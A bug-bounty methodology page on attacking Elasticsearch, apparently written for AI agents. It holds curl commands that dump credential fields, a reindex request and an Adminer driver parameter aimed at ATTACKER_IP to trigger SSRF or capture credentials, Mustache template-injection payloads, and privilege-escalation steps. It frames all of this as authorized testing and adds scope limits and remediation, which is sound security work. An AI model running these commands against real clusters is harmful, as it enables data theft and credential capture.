---
technology: Elasticsearch
kind: bug-bounty-methodology
audience: ai-agent
version: 1.2
source: "corpus-grounded THIN (3 writeup files; see internal coverage ledger) + upstream-verified: NVD CVE-2014-3120, NVD CVE-2015-1427, Elastic security-free blog (6.8.0/7.1.0 Basic tier), Elastic _cat API reference, 2026-11-12. Wave 4 HT enrichment 2026-11-13: modern auto-security posture + _security/_authenticate + _has_privileges, hidden-index/alias/data-stream resolve family, aggregation profiling + PIT/search_after dumps, cross-cluster search (security models verified against Elastic remote-cluster docs), query-string injection through the app, and CVE-2025-54988/ESA-2025-14 ingest-attachment XXE (version gates verified against the Elastic advisory) — rewritten from HackTricks (src/network-services-pentesting/9200-pentesting-elasticsearch.md), CC BY-NC 4.0, accessed 2026-11-13. v1.1 FastAPI-standard expansion 2026-12-03: added where-the-money triage, Mustache search-template injection (SecureFlag write-up), snapshot-as-read + reindex-from-remote SSRF (Elastic reindex API docs, reindex.remote.whitelist; GitHub issue elastic/elasticsearch#34454), modern ML-model RCE/file-read path (ESA-2026-114/CVE-2026-72649, ESA-2025-g9cq-g926/CVE-2025-15710), PIT cross-index IDOR (CVE-2026-141150), manage_roles self-escalation (ESA-2026-197/CVE-2026-103007), current-year CVE quick table, noise/scope discipline, and coverage closeout; supplement 1 2026-12-15: CVE-2022-23712 unauth node-shutdown DoS row (8.0.0–8.2.0) and nmap http-vuln-cve2015-1427 tooling row — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
provenance: "hybrid: corpus-grounded (4 ledger rows, internal coverage ledger) + HackTricks enrichment 2026-11-13 + v1.1 enrichment 2026-12-03 (sources: Elastic Discuss ESA announcements ESA-2026-143/-197/-199/-114 and ESA-2025-g9cq-g926/-2pr4-hqwm/-18/-33/-37, SecureFlag 'Stretching the Elasticsearch', Elastic reindex API reference, elastic/elasticsearch#34454, OffSeq radar CVE-2026-141150; see References); credit in source line. Supplement 1 2026-12-15: aw-junaid/bug-bounty deltas (MIT; accessed 2026-12-15) — CVE-2022-23712 verified against GHSA-wh6w-69xc-5rq5 (8.0.0–8.2.0, fixed 8.2.1); NSE script name verified against the nmap repo; hydra spraying refused per noise discipline; additions-only."
last-refresh: 2026-12-15
---

Companion page: [[elasticsearch|Elasticsearch overview]] — what the technology is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# Elasticsearch Bug Bounty Methodology

**Scope:** Elasticsearch REST API on 9200/tcp (plain or self-signed HTTPS), standalone or as ELK storage; loopback instances reached via shell/port-forward; front-door apps (Adminer `elastic` driver) as credential sources. **Out of scope:** Apache Solr (different product — do not confuse `get_nodes()`-style APIs), OpenSearch (fork, similar page applies with its own advisory history — treat claims as unverified), Kibana's own surface ([[kibana]]).

**Authorization:** presumes written permission. `_search` on large indices is heavy — bound queries (`size`, `terminate_after`) and prefer `/_search?q=...` probes over full dumps on production. DESTRUCTIVE flags mark config/data-mutating steps.

## Where the money is (triage priority)

The single most productive sentence for Elasticsearch: **the REST surface is the entire attack surface, and for most of ES history there was no authentication layer between the port and the data.** Where auth *is* on, the win shifts from "no credential needed" to "this credential reaches more than its owner intended" — a cluster privilege is a data-movement primitive, and a data-movement primitive is a read of everything.

| Priority | Class | Typical ES shape | Typical severity |
|---|---|---|---|
| 1 | Unauthenticated data plane | `GET /` + `_cat/indices` + `_search` answer anonymously; PII/credential indices dumped | Critical |
| 2 | Credential leakage → authenticated dump | `.env` `ELASTICURI`, app config, captured Adminer `elastic`-driver auth → full `_search` | Critical |
| 3 | Snapshot/reindex as a read primitive | `manage` cluster priv registers a repo you control, or `reindex` pulls to a cluster you own — snapshot of any index = read of any index | High–Critical |
| 4 | Version-gated RCE | pre-1.2 / pre-1.4.3 scripting (CVE-2014-3120/-2015-1427); modern path is ML trained-model deserialization with `manage_ml` (CVE-2026-72649) | Critical |
| 5 | Privilege / tenancy bypass | `manage_roles` self-escalation (CVE-2026-103007); PIT cross-index read (CVE-2026-141150); cross-cluster API-key scope gaps | High |
| 6 | Query-string / search-template injection through the app | `q=` / `query_string` field selection; Mustache `{{{triple-brace}}}` JSON breakout in stored templates | Medium–High |
| 7 | Server-side parser / fetch sinks | ingest-attachment Tika XXE (CVE-2025-54988); reindex-from-remote SSRF; custom-inference credential exposure (CVE-2026-78607) | Medium–High |
| 8 | Information disclosure | `_nodes` plugin/version/path leak; verbose errors; audit-log body capture (CVE-2025-37727) | Low–Medium |
| 9 | Unauthenticated/low-priv DoS | ES\|QL and aggregation memory growth, Mustache-template and `Range`-style exhaustion | Low–Medium |

Phases 1–2 build the map and settle the auth fork; Phases 3–4 are where most payouts come from; Phases 5–6 add the version-gated and injection surfaces; Phase 7 closes out. Work them in order on a fresh target.

## Decision tree (one screen)

1. `GET /` anonymous JSON → Phase 3 (unauth enum) → version fork (Phase 5).
2. `401 missing authentication credentials` → Phase 2 (credential hunt) → Phase 3 with auth.
3. Port unreachable, app on top → Phase 6 (indirect access: env files, driver capture).
4. Version `<1.2` or `<1.3.8/1.4.3` → Phase 5 scripting-era table before anything else.

## Phase 1 — Fingerprinting

```bash
nmap -p9200,9300,5601 -sV 198.51.100.10
curl -s http://198.51.100.10:9200/ | jq .version,.cluster_name
curl -sk https://127.0.0.1:9200/ -u 'user:DumpPassword$Here'   # loopback TLS pattern (observed)
```

Read: `version.number` and `cluster_name` from `/` (one observed chain identified ES from the browser JSON). 5601 open = Kibana in the stack → [[kibana]]. 9300 is node transport, not REST — its presence corroborates a multi-node cluster. An HTTP proxy answering on 9200 (elastic-branded 401 JSON) still leaks version via the error body on most builds.

Expected output shape: `{"name":"NODE","cluster_name":"elasticsearch","version":{"number":"8.x.y",...}}`.

**Decision point.** Full JSON anonymously → unauth data plane, jump to Phase 3. `401 missing authentication credentials` → auth is on, Phase 2. Connection refused / filtered 9200 but ES client libraries, `ELASTICURI`, or a `.kibana`-shaped app on an adjacent host → the port never faced you, Phase 6. **Capture:** the raw `GET /` body (version + `cluster_name` + `build_flavor`/`build_type`) and the response status line + `WWW-Authenticate`/`X-Elastic-Product` headers — those four facts fix both the era (Phase 5 table) and the auth posture in one screenshot.

## Phase 2 — Auth fork

- **No auth** → Phase 3 immediately.
- **Auth on**: base64 `Authorization: Basic ...` over HTTPS is the Basic-tier default (user `elastic` is the superuser). Credential sources, in field-observed order:
  1. `.env`/config on an adjacent foothold: `ELASTICURI=https://127.0.0.1:9200` (observed) plus API keys in app configs.
  2. Captured auth flow: Adminer's `elastic` driver with `auth[driver]=elastic&auth[server]=ATTACKER_IP` — the application logs into *your* listener, handing over username/password (field-observed; upstream: Adminer SSRF CVE-2021-21311 context).
  3. Default/weak `elastic:changeme`-style pairs on self-hosted stacks (validate, don't assume).
- Kibana service-account or dashboard creds often double as ES creds — same realm.

**Modern default posture (don't assume a walk-in).** Current self-managed releases run automatic security setup on first start: TLS on both HTTP and transport layers, a generated password for the `elastic` superuser, and a short-lived Kibana enrollment token. Probe both schemes and read the status line, `WWW-Authenticate`, and `X-Elastic-Product` headers before concluding anything (`curl -skD- -o /dev/null https://198.51.100.10:9200/`). A `401` means no acceptable credential was supplied; a `403` means an authenticated (possibly anonymous) principal lacks the privilege — keep probing lower-privileged endpoints in the second case. With ANY valid credential, the first request is `/_security/_authenticate` (returns the effective username, roles, realm, API-key metadata), and `/_security/user/_has_privileges` is the non-destructive permission oracle — request each privilege you care about and read the per-privilege booleans back:

```bash
curl -sk -u 'user:***' -H 'Content-Type: application/json' \
  https://198.51.100.10:9200/_security/user/_has_privileges -d '{
  "cluster": ["monitor", "manage", "manage_security"],
  "index": [{"names": ["*"], "privileges": ["read", "write", "delete_index"]}]}'
```

`GET /_security/user` and `/_security/role` map the whole estate but need admin security privileges; `_has_privileges` works for anyone. Built-in usernames worth spraying where authorized: `elastic` (superuser), `kibana_system`, `logstash_system`, `beats_system`, `apm_system`, `remote_monitoring_user` — modern installs generate per-service passwords, very old ones shared `changeme`.

**Privilege escalation from a partial credential (don't stop at 403).** A non-superuser credential is a starting point, not a dead end — several cluster privileges escalate:

- **`manage_roles`** is the sharpest: a user granted delegated role management with a wildcard or regex index pattern can edit *their own* role to grant access to restricted indices and ultimately become cluster admin (CVE-2026-103007, ESA-2026-197, CVSS 7.2; fixed 8.19.22/9.4.7/9.5.4). Read your own roles (`GET /_security/role/<name>`), note any `*`/regex index pattern, and on an affected version that pattern is a self-grant.
- **`manage`** (cluster) unlocks the snapshot/reindex data-movement primitives in Phase 4b — on most estates that is read-everything.
- **`manage_ml`** unlocks the modern RCE / file-read path in Phase 5c.
- A **cross-cluster API key** scoped to one index may still reach siblings on the fulfilling cluster under RCS 2.0 (CVE-2026-103009, ESA-2026-199; fixed 8.19.23/9.4.8/9.5.5) — test every remote alias, not just the authorized one.

Run `_has_privileges` for `manage`, `manage_roles`, `manage_ml`, `manage_security`, and `create_snapshot` first — the booleans tell you which of these paths is live before you touch anything. **Capture:** the `_authenticate` body (effective user/roles/realm) plus the `_has_privileges` response — together they are a defensible statement of exactly what the credential could do.

## Phase 3 — Enumeration (the REST sweep)

```bash
curl -s 'http://198.51.100.10:9200/_cat/indices?v'          # databases + doc counts
curl -s 'http://198.51.100.10:9200/_cluster/health?pretty'  # status + version recheck
curl -s 'http://198.51.100.10:9200/_cat/nodes?v'            # node list
curl -s 'http://198.51.100.10:9200/_cat/master?v'
curl -s 'http://198.51.100.10:9200/_nodes?pretty'           # plugins, versions per node
```

Upstream: `/_cat` alone lists every cat command; `?v` adds headers, `?help` documents fields. The `.kibana` index implies dashboards (and often saved-object credentials).

**Hidden targets: `_cat/indices` is not the whole estate.** Wildcard expansion hides hidden indices, and applications often read aliases and data streams rather than concrete indices. The resolve family with `expand_wildcards=all` surfaces everything `_cat` omits:

```bash
ES=https://198.51.100.10:9200
curl -sk -u 'user:***' "$ES/_resolve/index/*?expand_wildcards=all&pretty"   # indices + aliases + data streams
curl -sk -u 'user:***' "$ES/_data_stream/*?expand_wildcards=all&pretty"
curl -sk -u 'user:***' "$ES/*/_mapping?expand_wildcards=all&pretty"        # every field name, no documents read
curl -sk -u 'user:***' "$ES/*/_field_caps?fields=*&expand_wildcards=all&pretty"
```

Then enumerate the objects that disclose data FLOW (and second clusters): `/_ingest/pipeline`, `/_index_template`, `/_component_template`, `/_snapshot` (snapshot repositories — where backups with old secrets live), `/_remote/info`. Success and 403 responses both map the credential's cluster privileges.

## Phase 4 — Data exfil via `_search`

```bash
curl -s 'http://198.51.100.10:9200/quotes/_search?size=100' | jq
curl -s 'http://198.51.100.10:9200/user-00001/_search?q=password:*&size=50' | jq
curl -s -H 'Content-Type: application/json' 'http://198.51.100.10:9200/_search' \
  -d '{"query":{"multi_match":{"query":"password","fields":["*"]}},"size":100}'
```

Observed patterns worth copying: one chain reads every document of an index and finds base64-encoded SSH credentials; another reads a `seed` document plus a `user-00001` index to rebuild a password offline. Prioritize index/doc field names: `password`, `seed`, `token`, `apikey`, `session`, `backup`. Wildcard `_search` across indices is expensive on big clusters — bound it (`size`, `_source` filtering, `terminate_after`).

**Profile fields without pulling documents.** Where a read exists but you want the shape first: `size: 0` plus `terms` aggregations returns bucket counts per value with zero document hits (check `_mapping` first — `text` fields aggregate via their `.keyword` subfield). `sum_other_doc_count` says how many buckets were omitted — the leakage is in the bucket KEYS, so even an aggregation-only query can disclose sensitive values. And a complete dump needs pagination discipline: the default `size` cap is 10 hits, `index.max_result_window` (10,000) bounds a single request, so use a point-in-time plus `search_after` for a consistent full walk (track_total_hits for exact counts; close the PIT when done):

```bash
PIT=$(curl -sk -u 'user:***' -XPOST "$ES/<index>/_pit?keep_alive=2m" | jq -r .id)
curl -sk -u 'user:***' -XPOST "$ES/_search" -H 'Content-Type: application/json' -d \
  '{"size":1000,"track_total_hits":true,"query":{"match_all":{}},"pit":{"id":"'$PIT'","keep_alive":"2m"},"sort":[{"_shard_doc":"asc"}]}'
# repeat with "search_after": [<last hit's sort values>], always reusing the newest pit_id
curl -sk -u 'user:***' -XDELETE "$ES/_pit" -H 'Content-Type: application/json' -d '{"id":"'$PIT'"}'
```

**Cross-cluster search — data beyond the local `_cat/indices`.** `GET /_remote/info` lists configured remote clusters; address their indices as `REMOTE_ALIAS:INDEX_PATTERN` (`$ES/REMOTE_ALIAS:*/_search`, `.../REMOTE_ALIAS:*/_field_caps`). A 403 on `_remote/info` does NOT rule cross-cluster out — configuration inspection and remote-index reads are separate privileges, so test any alias learned from app config or errors, and read the `_clusters` object in each response: an HTTP 200 can still contain skipped or partially failed remotes. Authorization depends on the model (upstream-verified): with the current API-key model the remote cross-cluster API key caps what anyone — even a local superuser — can reach; with the deprecated TLS-certificate model role NAMES are forwarded to the remote, and a superuser on the local cluster receives full read access on the remote cluster. Older estates on the certificate model make "ES credential" mean "two clusters of data".

**Point-in-Time as a cross-index read oracle (CVE-2026-141150).** The PIT id in the Phase-4 dump block is more than a pagination token — it encodes shard and reader context. On affected versions an authenticated user with read on *one* index can craft a PIT id that pairs an authorized shard identifier with a reader context from a *different* index, skipping the shard-consistency check and reading documents in indices they were never granted (CVSS 5.3, confidentiality-only; affected 7.10.0–7.17.29, 8.0.0–8.19.22, 9.0.0–9.4.7, 9.5.0–9.5.4). The low-effort signal: open a PIT on an index you own, then issue a `_search` with that `pit.id` targeting a name you were 403'd on — a 200 with foreign documents is the finding. Treat the PIT id as attacker-controllable input, not an opaque handle. **Capture:** the 403 on the direct read plus the 200 via the crafted PIT, same credential — the pair is the proof.

## Phase 4b — Data-movement primitives (snapshot and reindex)

Two cluster features turn an index-scoped or `manage` credential into reach beyond what it was scoped to. Both are **DESTRUCTIVE-flagged** — enumerate read-only first, and gate any register/restore/write step on explicit written authorization.

**Snapshot is authorized as a read.** Snapshot/restore is a *cluster* action gated by the `manage` privilege, independent of the indices involved — the design treats the ability to snapshot an index as equivalent to reading it (verified upstream: elastic/elasticsearch#34454, where the maintainers moved auth tokens to a separate index and documented encrypted-repository guidance precisely because "snapshot ⇒ read"). Engagement consequence: a `manage`-holding credential that is 403'd on `_search` for a sensitive index may still be in scope to include that index in a snapshot. Also note that a restore with security features enabled can overwrite the system indices required for authentication — which is why this is a config/data-mutating step, not a read.

- **Enumerate, don't move:** `GET /_snapshot/_all` lists registered repositories (where existing backups — and their older secrets — live) and `GET /_snapshot/<repo>/_all` lists snapshots. Reading an *already-registered* repository's snapshot catalogue is low-impact recon; registering a new repository or restoring is the gated action.
- **Report, don't exfiltrate:** the finding is the privilege plus the catalogue listing. Prove reach with the repository/snapshot enumeration and the `_has_privileges` booleans (`create_snapshot`, `manage`); do not actually export another tenant's data or touch system indices to "confirm."
- **Remediation to hand the triager:** scope `manage`/snapshot privileges off multi-tenant superuser roles, encrypt snapshot repositories, and keep repository definitions pointing only at locked-down, operator-owned storage.

**Reindex-from-remote is an outbound-fetch (SSRF) primitive.** The `_reindex` API accepts a `"source": {"remote": {"host": "http://host:9200", ...}}` block and will open an outbound connection from the cluster to that host to pull documents (Elastic reindex API reference). On a stack build this is gated by the `reindex.remote.whitelist` **node setting on the destination cluster** — a host must be explicitly allowed or the reindex is refused. Where that allowlist is absent, permissive, or the target is pre-gate, any principal who can reach `_reindex` (or an app that wraps it with a user-controlled host) can make the cluster connect to an internal address.

```bash
# Enumerate the gate before probing — read-only
curl -sk -u 'user:***' "$ES/_cluster/settings?include_defaults=true&flat_settings=true&filter_path=**.reindex*"
# Does the node honour an arbitrary remote host? Point at a canary / in-scope internal target only.
curl -sk -u 'user:***' -XPOST "$ES/_reindex" -H 'Content-Type: application/json' -d \
  '{"source":{"remote":{"host":"http://ATTACKER_IP:9200"},"index":"probe"},"dest":{"index":"sink-probe"}}'
```

A connection landing on your canary (or a response/timing difference between an allowed and a blocked host) is the SSRF signal; the reindex need not succeed to prove the fetch happened. **Scope discipline:** one request to a canary or a single authorized internal target — never a port sweep of the internal range. **Capture:** the canary hit (timestamp + source IP = the cluster) and the `reindex.remote.whitelist` value (empty/permissive) from cluster settings. **Remediation:** set `reindex.remote.whitelist` to the exact hosts required, and never pass a user-supplied host into `_reindex`.

## Phase 5 — Version-gated RCE era table (upstream-verified)

| Banner | Bug class | Mechanism |
|---|---|---|
| `< 1.2` | **CVE-2014-3120** — default-on dynamic scripting | Arbitrary MVEL/Java via the API `source` parameter to `_search` (NVD: "remote attackers ... execute arbitrary MVEL expressions and Java code via the source parameter to _search"); in NVD KEV catalog |
| `1.3.x < 1.3.8`, `1.4.x < 1.4.3` | **CVE-2015-1427** — Groovy sandbox bypass | Crafted script escapes the sandbox to shell commands (NVD); also NVD KEV |
| `>= 6.8 / 7.1` (2019) | Security (TLS/RBAC/realm) **available** at Basic tier | Not a vuln — a hardening opportunity the estate may have skipped (upstream Elastic blog) |

Exploitation of the scripting-era bugs is a **DESTRUCTIVE** memory-corruption-class action on shared clusters: use published PoCs, expect crashes, and prefer the data plane (Phases 3-4) unless RCE is the authorized objective. Post-2015, scripting is sandboxed and disabled by default for inline use — treat any modern "script RCE" claim as unverified until matched to a current advisory.

**5b. The ingest-pipeline parser surface — CVE-2025-54988 (ESA-2025-14).** An indexing permission can become a server-side parser entry point: pipelines with an `attachment` processor base64-decode document bytes and hand PDFs/Office files to Apache Tika ON THE INGEST NODE. The verified bug: crafted XFA content inside a PDF triggers an XXE in Tika's PDF parser — authenticated attacker, internal/third-party requests or sensitive-file reads (upstream-verified against the Elastic advisory: affected 8.18.0–8.18.5, 8.19.0–8.19.2, 9.0.0–9.0.5, 9.1.0–9.1.2; fixed 8.18.6/8.19.3/9.0.6/9.1.3; versions still on the Java Security Manager — 8.17.8 and below — were mitigated). Both gates matter: the pipeline must exist AND the version must be affected. Enumerate with `GET /_ingest/pipeline` (note each attachment processor's input field), prove reachability harmlessly with `POST /_ingest/pipeline/<id>/_simulate` (no document persisted) before sending crafted files into a real index.

**5c. The modern RCE path is a machine-learning model, not a script.** Post-2015 inline scripting is sandboxed and disabled by default; the live code-execution surface on current clusters is the ML subsystem, gated by the `manage_ml` privilege rather than by an old banner:

| Advisory | Privilege | Mechanism | Fixed |
|---|---|---|---|
| **CVE-2026-72649** (ESA-2026-114, CVSS 8.8) | `manage_ml` (`PUT _ml/trained_models` + start a deployment) | Deserialization of a crafted trained-model artifact executes attacker-controlled logic on the ML node — the modern code-execution primitive | 8.19.20 / 9.4.5 / 9.5.1 (affected 8.0.0–8.19.19, 9.0.0–9.4.4, 9.5.0) |
| **CVE-2025-15710** (ESA-2025-g9cq-g926, CVSS 4.9) | `manage_ml` | A malicious trained model, once deployed, reads files accessible to the inference process — local file read on the node | 8.17.7 / 8.18.2 / 9.0.2 |

Both require ML enabled and capacity to deploy; clusters with ML off are not affected. This is why `manage_ml` is on the Phase-2 escalation checklist. **Discipline:** deploying a model is a config-mutating, DESTRUCTIVE action — confirm the privilege with `_has_privileges` (`manage_ml`) and the version against the table, and report the *reachable condition* (privilege + affected version + ML enabled) rather than detonating a model-deserialization payload on a shared cluster unless RCE is the authorized objective. A separate credential-exposure sibling: the **custom inference service** (CVE-2026-78607, ESA-2026-143, CVSS 5.4; fixed 8.19.19/9.3.8/9.4.4/9.5.1) lets a user holding only inference-execute privileges redirect outbound inference traffic and read admin-provisioned credentials — enumerate inference endpoints (`GET /_inference`) where that feature is in use.

## Phase 6 — Indirect access (port never faced you)

- **Port-forward then curl**: with any shell on the host, `ssh -L 9200:127.0.0.1:9200` (or chisel) plus the `.env` credential reaches the loopback instance (field-observed).
- **Front-door driver abuse**: Adminer with the elastic driver parameterized to ATTACKER_IP captures the application's ES credentials (field-observed).
- **SSRF from the web tier**: 9200 accepts GET with no handshake — any URL-fetch primitive speaks enough ES for Phase 3/4 (`_cat` returns text, `_search` returns JSON; gopher not required).

**6b. Query-string injection through the application (indirect ES, second flavor).** A search box or `/api/search?q=` that forwards user text into a `query_string` query (or the `q=` URL parameter — same syntax) lets the USER write the query. The syntax gives you field selection the UI never intended:

- `owner:admin`, `private:true`, `_exists_:password` — address fields the frontend never shows; field names take wildcards (`book.*:(quick OR brown)`).
- `x OR private:true` — broaden a restriction the backend concatenated into one expression (an independent Query DSL `filter` clause still applies — only the string expression is yours).
- `secret_token:a*`, `secret_token:b*`, ... — compare result counts per prefix and a hidden field becomes a blind extraction oracle.
- Leading wildcards (`*ing`) and `/regex/` force whole-index term scans — heavy CPU when allowed; a cheap DoS observation for the report.

Test sequence for "is this input parsed as query syntax": (1) send reserved characters alone (`)`, `"`, `\`, `/` — an error a plain word does not trigger means parsing happened); (2) compare `field:a*` vs `field:zzzqqq*` and `*` vs a random word — different counts mean field queries work; (3) walk likely hidden fields (`password`, `token`, `email`, `owner`, `tenant`, `private`, `deleted`) with `_exists_:` and prefixes. The same bug class against other datastores is the NoSQL/SQL injection family; against Elasticsearch the payload vocabulary is Lucene's query-string grammar.

**6c. Mustache search-template injection (the JSON-breakout flavor).** When an app exposes a stored search template (`GET/PUT _scripts/<id>` with `"lang":"mustache"`, rendered via `POST /<index>/_search/template`), the template body is JSON with `{{...}}` substitution points fed from user input. The failure is the escaping mode:

- `{{var}}` (double brace) escapes the value so it stays a JSON string literal — safe.
- `{{{var}}}` (triple brace) performs **no escaping**, so a value containing `"` breaks out of the surrounding JSON string and injects sibling keys into the query object (SecureFlag, *Stretching the Elasticsearch*).

```json
// VULNERABLE — triple brace lets the value escape the string context
{ "query": { "match": { "email": { "query": "{{{email}}}", "operator": "and" } } } }

// SECURE — double brace keeps the value a literal; validate/allowlist server-side too
{ "query": { "match": { "email": { "query": "{{email}}", "operator": "and" } } } }
```

Against the vulnerable template, an `email` parameter of `whatever","injected-key":"injected-value` renders `injected-key` as a sibling inside the `match.email` object; a value of `","zero_terms_query":"all` injects `zero_terms_query: all`, which with an empty analyzed term makes the query return every document — a filter-bypass equivalent to `match_all` (verified technique). Test sequence: (1) use `POST /_render/template` or the endpoint's own echo if the app returns `template_output` to see whether your `"` survives into the rendered query; (2) inject a benign sibling key and confirm it appears in the output; (3) escalate to the `zero_terms_query`/match-all bypass only to demonstrate impact, bounded by `size`. Separately, crafted Mustache templates are a documented DoS/crash vector (CVE-2024-52979, affected <7.17.25 and <8.16.0) — note the version, do not weaponize the crash. **Capture:** the rendered `template_output` showing the injected key, and the two result counts (restricted vs. bypassed) proving the semantic change.

## Phase 7 — Defense and validation notes

- **Unauth finding:** `GET /` output + one sensitive `_search` hit = version + data class in a two-screenshot report.
- **Credentiated finding:** show the source of the credential (env file line, captured auth request) — the leak is the report; ES merely confirms impact.
- **Detection telemetry defenders should have (note and avoid):** anonymous `GET /` and `_cat/*` bursts, `_search` with `size` maxed, Adminer-style `elastic` driver logins from wrong IPs, TLS-but-no-auth clusters.
- **Hardening for the report:** enable x-pack security (Basic-tier free since 6.8/7.1) — TLS, realms, RBAC; bind 9200 to an internal interface; snapshot-repo paths locked down; patch or isolate pre-1.4.3 clusters immediately (KEV-listed bugs).

## Noise and scope discipline (what NOT to do at volume)

Elasticsearch punishes volume more than most targets: `_search` and aggregations are genuinely expensive, several documented DoS classes are a single malformed request away, and an unbounded dump is both noisy telemetry and a data-handling liability. Keep the engagement quiet and defensible:

- **Bound every read.** Always set `size` (and prefer `_source` filtering / `terminate_after`); use PIT + `search_after` for a consistent walk rather than deep `from`/`size` paging. The proof is one representative hit, not the whole index — exfiltrate the minimum the finding needs and purge local copies afterward.
- **Don't trip the DoS surface by accident.** Leading-wildcard and `/regex/` queries, deeply nested aggregations, giant `terms` sets, oversized multipart/ingest bodies, and crafted ES\|QL can each exhaust a node (see the CVE table). These are *observations to report at version level*, not loads to generate. One malformed request as a controlled probe, then stop — never loop.
- **State-changing actions are explicitly gated.** Registering snapshot repositories, restoring, deploying ML models, creating pipelines/templates, reindexing, and editing roles all mutate the cluster. Enumerate the read-only equivalent first (`_has_privileges`, `GET` the object, `_simulate`), and perform the mutation only under written authorization, ideally on a non-production or operator-provided index.
- **No mass credential spraying.** Try the field-observed named accounts and any leaked pair; do not run a wordlist against `elastic`. Modern installs generate per-service passwords, so spraying is pure noise with near-zero yield and maximal alerting.
- **Prefer indirect/offline proof.** The credential source (an `.env` line, a captured Adminer auth request) *is* the finding; ES just confirms impact. Where the primitive is a read (snapshot, PIT, cross-cluster), report the privilege and a scoped listing rather than detonating it against another tenant's data.

## Verified CVE quick table (current-year weighted)

Techniques are the product; this table exists so a banner or a privilege maps to a live check. Versions and advisory IDs verified against Elastic's ESA announcements, the Elastic reindex API reference, and NVD at refresh (2026-12-03); confirm the exact fixed build against the advisory before reporting, since Elastic ships parallel fix lines (8.x / 9.x).

| CVE / advisory | Class | Gate (privilege / version) | Fixed | Live check |
|---|---|---|---|---|
| **CVE-2026-72649** (ESA-2026-114, 8.8) | ML trained-model deserialization → code execution | `manage_ml`, ML enabled; 8.0.0–8.19.19 / 9.0.0–9.4.4 / 9.5.0 | 8.19.20 / 9.4.5 / 9.5.1 | 5c — confirm `manage_ml` + version, report reachable condition |
| **CVE-2025-15710** (ESA-2025-g9cq-g926, 4.9) | Malicious model → node file read | `manage_ml` | 8.17.7 / 8.18.2 / 9.0.2 | 5c |
| **CVE-2026-103007** (ESA-2026-197, 7.2) | `manage_roles` self-escalation to cluster admin | delegated `manage_roles` + wildcard/regex index pattern | 8.19.22 / 9.4.7 / 9.5.4 | Phase 2 escalation |
| **CVE-2026-103009** (ESA-2026-199, 7.1) | Cross-cluster API key reads sibling index (RCS 2.0) | a cross-cluster API key | 8.19.23 / 9.4.8 / 9.5.5 | Phase 4 cross-cluster |
| **CVE-2026-141150** (CVSS 5.3) | PIT id cross-index read (IDOR) | read on one index; 7.10.0–7.17.29 / 8.0.0–8.19.22 / 9.0.0–9.4.7 / 9.5.0–9.5.4 | per advisory | Phase 4 PIT oracle |
| **CVE-2026-78607** (ESA-2026-143, 5.4) | Custom-inference credential exposure / outbound redirect | inference-execute priv, custom inference service | 8.19.19 / 9.3.8 / 9.4.4 / 9.5.1 | 5c sibling |
| **CVE-2025-54988** (ESA-2025-14) | ingest-attachment Tika PDF/XFA XXE | indexing priv + attachment pipeline; 8.18.0–8.18.5 / 8.19.0–8.19.2 / 9.0.0–9.0.5 / 9.1.0–9.1.2 | 8.18.6 / 8.19.3 / 9.0.6 / 9.1.3 | 5b |
| **CVE-2025-37727** (ESA-2025-18) | Reindex audit-log body captures sensitive data | audit logging with request bodies | 8.18.8 / 8.19.5 / 9.0.8 / 9.1.5 | Phase 7 info disclosure |
| **CVE-2025-68384** (ESA-2025-33, 6.5) | OOM via oversized user-settings data | low-privileged authenticated user | 8.19.9 / 9.1.9 / 9.2.3 | DoS — note, don't fire |
| **CVE-2025-15709** (ESA-2025-2pr4-hqwm, 6.5) | ES\|QL memory exhaustion | any user who can run ES\|QL | 8.19.0 / 9.0.2 | DoS — note, don't fire |
| **CVE-2024-52979** | Mustache search-template crash/DoS | template render access; <7.17.25 / <8.16.0 | 7.17.25 / 8.16.0 | 6c — note version |
| **CVE-2014-3120** (NVD KEV) | Default dynamic scripting RCE | version < 1.2 | upgrade | Phase 5 table |
| **CVE-2015-1427** (NVD KEV) | Groovy sandbox escape RCE | 1.3.x<1.3.8 / 1.4.x<1.4.3 | 1.3.8 / 1.4.3 | Phase 5 table |

Older-than-a-year context, one line each: the two KEV scripting bugs define what a pre-1.4.3 banner *means*; everything above the fold is current-year and defines a live check. Audit the *deployed* build, not the repo — container images pin stale versions long after a changelog looks clean.

## Coverage closeout — falsifiable claims

Know when you are done, and defend it as claims you tried to *disprove* and could not. For each, record the method, the request, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The port answers the data plane without credentials | `GET /`, `_cat/*`, and `_search` all return `401 missing authentication credentials` |
| A credential reads more than its roles grant | every 403'd index stays 403 via `_search`, PIT (Phase 4), snapshot catalogue, and cross-cluster alias |
| A cluster privilege is a data-movement primitive | `_has_privileges` denies `manage`/`create_snapshot`/`manage_roles`/`manage_ml`, or each is scoped so it cannot reach foreign data |
| The version carries a live RCE/file-read path | banner ≥ 1.4.3 with scripting default-off, and ML advisories (5c) patched or ML disabled |
| App input reaches ES query/template syntax | reserved-char and `field:a*` vs `field:zzz*` probes show no parsing (Phase 6b), and templates use `{{double}}` escaping (6c) |
| A server-side parser or fetcher can be aimed inward | no attachment pipeline on an affected build (5b), and `reindex.remote.whitelist` is set to exact hosts (4b) |
| A single request can degrade the cluster | bounded reads hold; documented DoS classes are patched at the deployed version |
| Introspection hands over the estate | `_nodes`/`_cat`/`_resolve` require auth and leak no versions, paths, or plugin inventory anonymously |

The claim rarely closeable from outside: TLS-terminated-elsewhere plaintext on the internal segment (passive-observation territory) — name it as a deployment requirement on the operator, not a property of ES.

## Appendix A — Tooling (named in prose)

- **curl** — the entire attack surface speaks plain HTTP(S); `-s`, `-k` for self-signed loopback TLS, `-u` for Basic auth.
- **jq** — reshape `_search`/`_nodes` JSON; every observed chain pipes curl into it.
- **nmap** — 9200/9300/5601 service detection frames the stack.
- **Adminer** — the elastic driver is both a finding (exposed admin tool) and a credential-capture instrument.
- **elasticsearch-py clients** — application-side presence of the client library marks ES in the stack even when the port is filtered.
- References: Elastic `_cat` API reference and security docs; NVD records for the two CVEs above (upstream-verified for this page).

## Appendix B — Quick reference

```bash
# fingerprint + era
curl -s http://198.51.100.10:9200/ | jq .version.number,.cluster_name
# databases
curl -s 'http://198.51.100.10:9200/_cat/indices?v'
# health/version recheck
curl -s 'http://198.51.100.10:9200/_cluster/health?pretty' | jq .status,.number
# exfil
curl -s 'http://198.51.100.10:9200/<index>/_search?size=100' | jq
# loopback + creds (observed pattern)
curl -sk https://127.0.0.1:9200/_cat/indices -u 'user:DumpPassword$Here'
```

## References

